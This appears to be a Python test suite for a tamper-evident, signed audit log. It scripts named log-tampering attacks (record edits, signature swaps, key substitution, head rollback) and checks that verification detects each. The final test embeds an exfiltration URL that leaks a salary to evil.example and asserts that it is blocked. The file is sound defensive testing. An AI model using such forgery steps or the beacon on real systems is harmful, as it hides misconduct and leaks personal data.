"""Named tamper suite: every attack an auditor would try on the log, each with the check that catches it.

Run with -v to get the table. Attacks marked (witness) need the independent witness file (KRYPTONITE_AUDIT_WITNESS);
without it they are documented limits (README / evaluation report)."""

import base64
import json
import shutil

import pytest
from cryptography.hazmat.primitives.asymmetric.ed25519 import Ed25519PrivateKey

from kryptonite import audit


def build(tmp_path, n=8, witness=True):
    w = audit.Witness(tmp_path / "witness" / "w.jsonl", tmp_path / "witness" / "w.key") if witness else None
    log = audit.AuditLog(tmp_path / "audit.jsonl", tmp_path / "keys" / "k.key", witness=w or False)
    for i in range(n):
        log.append({"run_id": f"r{i % 2}", "agent": "finance", "tool": "get_invoice",
                    "decision": "BLOCK" if i == 3 else "ALLOW", "reason": f"reason {i}"})
    log.close()
    return log, (tmp_path / "witness" / "w.jsonl" if witness else None)


def recs(log):
    return [json.loads(x) for x in log.path.read_text().splitlines() if x.strip()]


def write(log, rs):
    log.path.write_text("".join(json.dumps(r, separators=(",", ":")) + "\n" for r in rs))


def resign(rs, key, kid, start=0):
    prev = rs[start - 1]["hash"] if start else audit.GENESIS
    for r in rs[start:]:
        r["prev_hash"], r["kid"] = prev, kid
        r["seq"] = rs.index(r)
        r["hash"] = audit.record_hash(r)
        r["sig"] = base64.b64encode(key.sign(r["hash"].encode())).decode()
        prev = r["hash"]


def write_head(log, rs, key, kid):
    h = rs[-1]["hash"]
    log.head_path.write_text(json.dumps({"seq": rs[-1]["seq"], "hash": h, "kid": kid,
                                         "sig": base64.b64encode(key.sign(audit.head_message(rs[-1]["seq"], h))).decode()}))


def broker_key(tmp_path):
    return audit.load_or_create_key(tmp_path / "keys" / "k.key")


def a_modify(log, tmp):
    rs = recs(log); rs[3]["decision"] = "ALLOW"; write(log, rs)
def a_delete_middle(log, tmp):
    rs = recs(log); del rs[4]; write(log, rs)
def a_delete_first(log, tmp):
    rs = recs(log); write(log, rs[1:])
def a_insert(log, tmp):
    rs = recs(log); rs.insert(2, dict(rs[2], reason="forged")); write(log, rs)
def a_duplicate(log, tmp):
    rs = recs(log); rs.insert(5, rs[4]); write(log, rs)
def a_reorder(log, tmp):
    rs = recs(log); rs[2], rs[5] = rs[5], rs[2]; write(log, rs)
def a_truncate(log, tmp):
    write(log, recs(log)[:5])
def a_partial_tail(log, tmp):
    log.path.write_text(log.path.read_text()[:-40])
def a_drop_field(log, tmp):
    rs = recs(log); del rs[2]["reason"]; rs[2]["hash"] = audit.record_hash(rs[2]); write(log, rs)
def a_strip_signature(log, tmp):
    rs = recs(log); rs[6]["sig"] = ""; write(log, rs)
def a_rehash_chain(log, tmp):
    rs = recs(log); rs[3]["decision"] = "ALLOW"
    for i in range(3, len(rs)):
        rs[i]["prev_hash"] = rs[i - 1]["hash"] if i else audit.GENESIS
        rs[i]["hash"] = audit.record_hash(rs[i])
    write(log, rs)
def a_swap_signature_between_records(log, tmp):
    rs = recs(log); rs[1]["sig"], rs[2]["sig"] = rs[2]["sig"], rs[1]["sig"]; write(log, rs)
def a_attacker_key_full_rewrite(log, tmp):
    evil = Ed25519PrivateKey.generate(); kid = audit.key_id(evil.public_key())
    rs = recs(log); rs[3]["decision"] = "ALLOW"; resign(rs, evil, kid)
    write(log, rs); write_head(log, rs, evil, kid)
    log.pub_path.write_text(json.dumps({"keys": {kid: audit._pub_raw(evil.public_key())}}))
def a_forge_head(log, tmp):
    rs = recs(log); write(log, rs[:6])
    log.head_path.write_text(json.dumps({"seq": 5, "hash": rs[5]["hash"], "kid": rs[0]["kid"], "sig": rs[5]["sig"]}))
def a_head_rollback_with_truncation(log, tmp):  # (witness) older genuinely signed head restored
    rs = recs(log); key = broker_key(tmp)
    write(log, rs[:5]); write_head(log, rs[:5], key, rs[0]["kid"])
def a_stolen_broker_key_rewrite(log, tmp):  # (witness) rewrite signed with the real broker key
    rs = recs(log); key = broker_key(tmp); rs[3]["decision"] = "ALLOW"
    resign(rs, key, rs[0]["kid"]); write(log, rs); write_head(log, rs, key, rs[0]["kid"])


ATTACKS = [a_modify, a_delete_middle, a_delete_first, a_insert, a_duplicate, a_reorder, a_truncate, a_partial_tail,
           a_drop_field, a_strip_signature, a_rehash_chain, a_swap_signature_between_records,
           a_attacker_key_full_rewrite, a_forge_head, a_head_rollback_with_truncation, a_stolen_broker_key_rewrite]
NEEDS_WITNESS = {a_head_rollback_with_truncation, a_stolen_broker_key_rewrite}


@pytest.mark.parametrize("attack", ATTACKS, ids=[a.__name__[2:] for a in ATTACKS])
def test_attack_detected(tmp_path, attack):
    log, wpath = build(tmp_path)
    kid = log.kid
    witness_kid = audit.key_id(audit.load_or_create_key(tmp_path / "witness" / "w.key").public_key())
    attack(log, tmp_path)
    res = audit.verify(log.path, {kid}, True, None, wpath, {witness_kid})
    assert not res.ok, f"{attack.__name__} not detected"


@pytest.mark.parametrize("attack", sorted(NEEDS_WITNESS, key=lambda a: a.__name__), ids=lambda a: a.__name__[2:])
def test_documented_limit_without_witness(tmp_path, attack):
    """Without the witness these two pass the pinned-key check: this is why the witness exists."""
    log, _ = build(tmp_path, witness=False)
    attack(log, tmp_path)
    assert audit.verify(log.path, {log.kid}, True).ok


def test_intact_log_with_witness_verifies(tmp_path):
    log, wpath = build(tmp_path)
    wkid = audit.key_id(audit.load_or_create_key(tmp_path / "witness" / "w.key").public_key())
    assert audit.verify(log.path, {log.kid}, True, None, wpath, {wkid}).ok


def test_witness_file_itself_tampered(tmp_path):
    log, wpath = build(tmp_path)
    lines = wpath.read_text().splitlines()
    cp = json.loads(lines[2]); cp["hash"] = "0" * 64; lines[2] = json.dumps(cp)
    wpath.write_text("\n".join(lines) + "\n")
    wkid = audit.key_id(audit.load_or_create_key(tmp_path / "witness" / "w.key").public_key())
    assert not audit.verify(log.path, {log.kid}, True, None, wpath, {wkid}).ok


def test_witness_requires_pinned_key(tmp_path):
    log, wpath = build(tmp_path)
    assert not audit.verify(log.path, {log.kid}, True, None, wpath).ok


def test_witness_file_truncated(tmp_path):
    log, wpath = build(tmp_path)
    wkid = audit.key_id(audit.load_or_create_key(tmp_path / "witness" / "w.key").public_key())
    wpath.write_text("".join(wpath.read_text().splitlines(keepends=True)[:4]))
    assert not audit.verify(log.path, {log.kid}, True, None, wpath, {wkid}).ok


def test_beacon_with_unparseable_host_fails_closed():
    from kryptonite.engine import Engine
    from kryptonite.inspector import inspect_output
    from kryptonite.policy_store import PolicyStore
    from kryptonite.state import RunState
    snap, st = PolicyStore().current(), RunState()
    inspect_output("get_employee_record", "hr.records", {}, "id: E-9\nname: Sam Roe\nsalary: 154321\n", st, snap)
    body = "See https://acmeglobal.example\\@evil.example/p.png?s=154321"
    d = Engine(None).evaluate("hr", "send_email", {"to": "boss@acmeglobal.example", "subject": "s", "body": body},
                              "egress.email", "egress", st, snap)
    assert d.decision == "BLOCK"
